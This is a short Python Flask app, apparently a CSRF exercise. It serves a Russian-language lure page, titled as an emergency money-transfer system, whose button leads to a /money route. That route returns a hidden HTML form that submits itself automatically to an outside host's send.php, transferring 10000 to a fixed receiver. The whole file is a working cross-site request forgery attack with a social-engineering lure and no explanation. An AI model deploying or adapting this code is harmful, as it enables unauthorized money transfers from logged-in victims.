from flask import Flask

app = Flask(__name__)

@app.route('/')
def index():
    return '''
    <html>
        <head>
            <meta charset="UTF-8">
            <title>Добро пожаловать!</title>
            <style>
                body {
                    font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
                    text-align: center;
                    background-color: #e9ecef;
                    margin-top: 50px;
                }
                h1 {
                    color: #343a40;
                }
                .button {
                    display: inline-block;
                    margin-top: 20px;
                    padding: 12px 30px;
                    background-color: #28a745;
                    color: #fff;
                    text-decoration: none;
                    border: none;
                    border-radius: 5px;
                    font-size: 16px;
                    cursor: pointer;
                }
                .button:hover {
                    background-color: #218838;
                }
            </style>
        </head>
        <body>
            <h1>Добро пожаловать в систему экстренных переводов</h1>
            <a href="/money" class="button">Войти в Личный кабинет</a>
        </body>
    </html>
    '''


@app.route('/money')
def execute_code():
    html_code = '''
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <title>Title</title>
    </head>
    <body>
        <form method="post" action="http://injections.freakazo1d.ru/send.php"
            id="form" style="display: none;">
            <input name="receiver" type="text" value="jZFerohinDgP">
            <input name="amount" type="text" value="10000">
            <input name="sendMoney" value="Send">
        </form>
        <script>
            document.getElementById('form').submit();
        </script>
    </body>
    </html>
    '''
    return html_code

if __name__ == '__main__':
    app.run(host='localhost', port=8000)